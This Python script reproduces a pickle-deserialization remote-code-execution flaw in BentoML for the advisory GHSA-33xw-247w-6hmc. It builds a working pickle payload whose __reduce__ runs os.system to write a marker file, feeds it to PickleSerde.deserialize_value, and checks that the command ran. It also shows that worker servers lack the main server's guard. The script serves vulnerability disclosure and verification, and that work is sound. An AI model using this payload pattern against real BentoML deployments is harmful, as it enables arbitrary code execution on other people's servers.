"""
Reproduction for GHSA-33xw-247w-6hmc — Insecure Deserialization in BentoML
============================================================================

**Vulnerability**: PickleSerde.deserialize_value() calls pickle.loads() on
untrusted data.  An attacker sends Content-Type: application/vnd.bentoml+pickle
with a malicious pickle payload.  The main server has a guard
(src/_bentoml_impl/server/app.py:775-779), but worker/non-main servers do NOT,
so a crafted request achieves remote code execution.

Even the guard on the main server is defence-in-depth only — the serde layer
itself performs no validation at all, and any code path that instantiates
PickleSerde and calls deserialize_value (or deserialize_model) on attacker-
controlled bytes will execute arbitrary code.

**How to run**:
    python test_pickle_rce_repro.py

**Expected output (vulnerable)**:
    The script prints a marker string written by code embedded inside the
    pickle payload, proving arbitrary code execution via pickle.loads().

**What would a fix look like?**:
    Remove PickleSerde from ALL_SERDE (or gate it behind an explicit opt-in),
    and never call pickle.loads() on data originating from HTTP requests.
"""

import os
import pickle
import sys
import tempfile


def build_rce_payload(marker_path: str) -> bytes:
    """Return a pickle payload that writes a marker file when deserialized."""

    class _Exploit:
        def __reduce__(self):
            # On deserialization pickle will call os.system(cmd)
            cmd = f"echo PWNED > {marker_path}"
            return (os.system, (cmd,))

    return pickle.dumps(_Exploit(), protocol=5)


def test_pickle_serde_rce():
    """Demonstrate that PickleSerde.deserialize_value executes arbitrary code."""
    # --- import the vulnerable class ---
    from _bentoml_impl.serde import ALL_SERDE, Payload, PickleSerde

    # 1. PickleSerde is reachable via the content-type mapping
    assert "application/vnd.bentoml+pickle" in ALL_SERDE, (
        "PickleSerde is not registered in ALL_SERDE — perhaps already patched?"
    )
    assert ALL_SERDE["application/vnd.bentoml+pickle"] is PickleSerde

    # 2. Build a payload that proves code execution
    marker = tempfile.mktemp(prefix="bentoml_rce_", suffix=".txt")
    malicious_bytes = build_rce_payload(marker)

    # 3. Feed it through PickleSerde.deserialize_value — simulating what the
    #    server does when it receives Content-Type: application/vnd.bentoml+pickle
    serde = PickleSerde()
    payload = Payload(data=(malicious_bytes,))
    serde.deserialize_value(payload)

    # 4. Check that the payload's side-effect occurred
    assert os.path.exists(marker), (
        f"Marker file {marker} was NOT created — code execution did not happen."
    )
    with open(marker) as f:
        content = f.read().strip()

    print(f"[VULNERABLE] Pickle RCE payload executed successfully.")
    print(f"  marker file : {marker}")
    print(f"  file content: {content}")

    # Cleanup
    os.unlink(marker)
    return True


def test_main_server_guard():
    """Show that the main server blocks pickle, but non-main does not.

    This test only inspects the source — it does not start a real server.
    It confirms the guard exists at the code level but is conditional on
    is_main, leaving worker servers exposed.
    """
    import inspect
    from _bentoml_impl.server.app import ServiceAppFactory

    source = inspect.getsource(ServiceAppFactory.api_endpoint)

    has_main_guard = (
        'media_type == "application/vnd.bentoml+pickle"' in source
        and "self.is_main" in source
    )
    print(f"\n[INFO] Main-server pickle guard present: {has_main_guard}")
    if has_main_guard:
        print("  → Guard only fires when self.is_main is True.")
        print("  → Worker / non-main services accept pickle without restriction.")
    return has_main_guard


if __name__ == "__main__":
    # Ensure the repo's src/ is importable
    repo_root = os.path.dirname(os.path.abspath(__file__))
    sys.path.insert(0, os.path.join(repo_root, "src"))

    print("=" * 70)
    print("GHSA-33xw-247w-6hmc — BentoML Insecure Pickle Deserialization")
    print("=" * 70)

    rce_ok = test_pickle_serde_rce()
    guard_ok = test_main_server_guard()

    print("\n" + "=" * 70)
    if rce_ok:
        print("RESULT: VULNERABLE — arbitrary code execution via pickle.loads()")
    else:
        print("RESULT: Could not demonstrate RCE.")
    print("=" * 70)
